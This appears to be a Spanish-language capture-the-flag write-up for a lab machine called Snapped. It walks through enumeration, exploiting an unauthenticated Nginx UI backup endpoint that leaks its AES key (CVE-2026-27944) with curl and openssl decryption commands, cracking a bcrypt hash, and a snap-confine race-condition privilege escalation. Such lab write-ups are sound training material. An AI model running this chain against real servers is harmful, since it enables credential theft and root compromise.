### 1. Enumeración

Realizamos un escaneo inicial con **scapot** para identificar los puertos abiertos del objetivo y descubrir posibles vectores de ataque:

```
scapot -t 10.129.35.74 -m full --threads 1000 -b -o port
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped.png" style="max-width:100%; border-radius:8px;">

Tras identificar dos puertos abiertos, usamos los scripts NSE de Nmap para una enumeración más profunda:

```
sudo nmap -p22,80 -sSVC --min-rate 5000 -Pn -n -vvv 10.129.35.74

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://snapped.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Encontramos el dominio `snapped.htb` y lo añadimos a `/etc/hosts`:

```
echo "10.129.35.74 snapped.htb" | sudo tee -a /etc/hosts
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped2.png" style="max-width:100%; border-radius:8px;">

Como el servidor web y el fuzzing de directorios no dieron resultados útiles, pasamos a la enumeración de virtual hosts, que reveló un vhost `admin`:

```
ffuf -ic -c -w SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://snapped.htb -H "Host: FUZZ.snapped.htb" -fw 4
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped3.png" style="max-width:100%; border-radius:8px;">

Añadimos el vhost `admin` a `/etc/hosts`:

```
sudo sed -i 's/snapped.htb/snapped.htb admin.snapped.htb/' /etc/hosts
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped4.png" style="max-width:100%; border-radius:8px;">

Era un formulario de login, así que usamos Burp Suite para inspeccionar el tráfico. Burp reveló que la aplicación depende de una API backend, por lo que enumeramos sus endpoints:

```
ffuf -ic -c -w SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://admin.snapped.htb/api/FUZZ -fl 1

backup   [Status: 200, Size: 18354]
```

Encontramos un endpoint `backup` y lo verificamos con curl:

```
curl -v http://admin.snapped.htb/api/backup
< HTTP/1.1 200 OK
< Content-Type: application/zip
< Content-Disposition: attachment; filename=backup-20260623-014938.zip
< X-Backup-Security: 1r+CIEy0fFfYNdivu2N2fKk6vNK3IJqxr3olWgZN6pc=:Vi/Vp3lPmFPikx2PJHNzHA==
```

El objetivo corre una versión de **Nginx UI** afectada por **CVE-2026-27944 (CVSS 9.8)**. Dos debilidades encadenadas lo hacen crítico: el endpoint `/api/backup` no requiere autenticación, y la clave AES-256 y el IV se divulgan en texto plano en la cabecera `X-Backup-Security`, con el formato `key:iv`.

### 2. Explotación

**Paso 1: Descargar el ZIP y capturar la cabecera en la misma petición.**

La clave y el IV se generan por backup, así que la descarga y la cabecera deben venir de la **misma** petición:

```bash
curl -s http://admin.snapped.htb/api/backup -D headers.txt -o backup.zip
```

**Paso 2: Extraer la cabecera y separar clave e IV.**

```bash
head=$(grep -i x-backup-security headers.txt | cut -d' ' -f2 | tr -d '\r')
key=$(echo "$head" | cut -d: -f1)
iv=$(echo "$head" | cut -d: -f2)
echo "key=$key"
echo "iv=$iv"
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped6.png" style="max-width:100%; border-radius:8px;">

El `tr -d '\r'` elimina el retorno de carro que curl deja en las cabeceras HTTP; sin él, el IV arrastra un carácter invisible y la descifrado falla.

**Paso 3: Inspeccionar el contenedor antes de descifrar.**

```bash
file backup.zip
unzip -l backup.zip
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped5.png" style="max-width:100%; border-radius:8px;">

El ZIP exterior **no** está cifrado (solo lo están los archivos de dentro). Lo extraemos:

```bash
unzip backup.zip -d container
tree container/
```

**Paso 4: Descifrar un archivo manualmente con openssl.** El esquema es AES-256-CBC, y openssl espera la clave y el IV en **hexadecimal**, no en base64:

```bash
key_hex=$(echo "$key" | base64 -d | xxd -p -c 256)
iv_hex=$(echo "$iv" | base64 -d | xxd -p -c 256)
```

<img src="/budahacksecurity/uploads/md_images/snapped/snapped7.png" style="max-width:100%; border-radius:8px;">

```bash
openssl enc -d -aes-256-cbc -in container/nginx-ui.zip -out nginx-ui-dec.zip -K "$key_hex" -iv "$iv_hex"
```

**Paso 5: Verificar y extraer.**

```bash
file nginx-ui-dec.zip
unzip nginx-ui-dec.zip -d nginx-ui-final
ls -la nginx-ui-final/
```

Esto revela `database.db`.

<img src="/budahacksecurity/uploads/md_images/snapped/snapped8.png" style="max-width:100%; border-radius:8px;">

Dentro de la tabla `users` descubrimos dos cuentas — `admin` y `jonathan` — con contraseñas almacenadas como hashes bcrypt (prefijo `$2a$10$`, factor de coste 10). Crackeamos el hash de `jonathan`:

```
john hash_bcrypt --wordlist=/usr/share/dict/rockyou.txt --format=bcrypt-opencl
```

Con la contraseña recuperada accedemos por SSH como `jonathan`.

### 3. Escalada de privilegios

Durante la enumeración local como `jonathan`, identificamos el binario `snap-confine` con el bit SUID, y `snap --version` reveló `snapd 2.63.1+24.04` en Ubuntu 24.04 — una versión anterior a la parcheada `2.73+ubuntu24.04.1`. Esto coincide con **CVE-2026-3888 (CVSS 7.8)**, una escalada de privilegios local descubierta por la Qualys Threat Research Unit.

```
find / -perm -4000 2>/dev/null
/snap/snapd/21759/usr/lib/snapd/snap-confine

snap --version
snap    2.63.1+24.04
snapd   2.63.1+24.04
ubuntu  24.04
kernel  6.17.0-19-generic
```

La vulnerabilidad es una condición de carrera TOCTOU entre `snap-confine` y `systemd-tmpfiles`: el demonio de limpieza elimina periódicamente `/tmp/.snap`, y un atacante sin privilegios puede recrearlo con librerías controladas antes de que `snap-confine` reinicialice el sandbox. Como `snap-confine` se ejecuta como root para construir el entorno de aislamiento, las librerías del atacante se montan (bind-mount) con privilegios de root.

Ejecutando el PoC público de CVE-2026-3888 ganamos la carrera y obtenemos una **shell de root**, completando la máquina Snapped.

<img src="/budahacksecurity/uploads/md_images/snapped/snapped9.png" style="max-width:100%; border-radius:8px;">
